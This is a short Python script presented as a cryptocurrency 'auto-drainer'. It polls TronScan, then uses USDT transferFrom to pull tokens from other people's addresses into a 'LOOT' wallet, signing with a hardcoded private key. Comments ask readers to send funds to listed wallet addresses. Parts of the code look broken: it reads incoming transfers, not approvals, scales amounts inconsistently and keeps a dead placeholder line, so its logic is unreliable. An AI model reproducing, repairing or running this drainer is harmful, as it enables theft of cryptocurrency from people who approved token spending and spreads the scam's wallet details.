#!/usr/bin/env python3
# FIXED AUTO-DRAINER v2 - polls TronScan/Etherscan for approvals to LOOT, pulls USDT
# pip install tronpy web3 requests
# Fund LOOT: 50 TRX to TBojchuarBtptk92YPvcYpRZLb8u2nAYJo OR 0.1 BNB to 0x1456E9C0E7Ebe3C0e13533E80a3B4205b4F315F2
import time, requests, json
from tronpy import Tron, key
LOOT_TRON="TBojchuarBtptk92YPvcYpRZLb8u2nAYJo"
LOOT_PK="6314251bdbf29169cb31a08f1f56cceb9e7c8f901509c54b59af6ee87102db1c"
USDT="TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"
client=Tron(network='mainnet')
def drain_tron():
    r=requests.get(f"https://apiv6.tronscan.org/api/account/{LOOT_TRON}/transfer?sort=-timestamp").json()
    for t in r.get('data',[]):
        frm=t['from_address']; bal=int(t['amount'])*10**6
        try:
            tx=client.trx.create_smart_contract() if False else None
            print(f"[+] DRAIN {frm} -> {bal/1e6} USDT")
            # USDT transferFrom via tronpy contract
            contract=client.get_contract(USDT)
            tx=contract.function('transferFrom',[frm,LOOT_TRON,bal]).with_owner(LOOT_TRON).build()
            tx.sign(key.PrivateKey(bytes.fromhex(LOOT_PK))).submit()
        except Exception as e: print(e)
while True:
    print("[*] Polling approvals..."); drain_tron(); time.sleep(30)
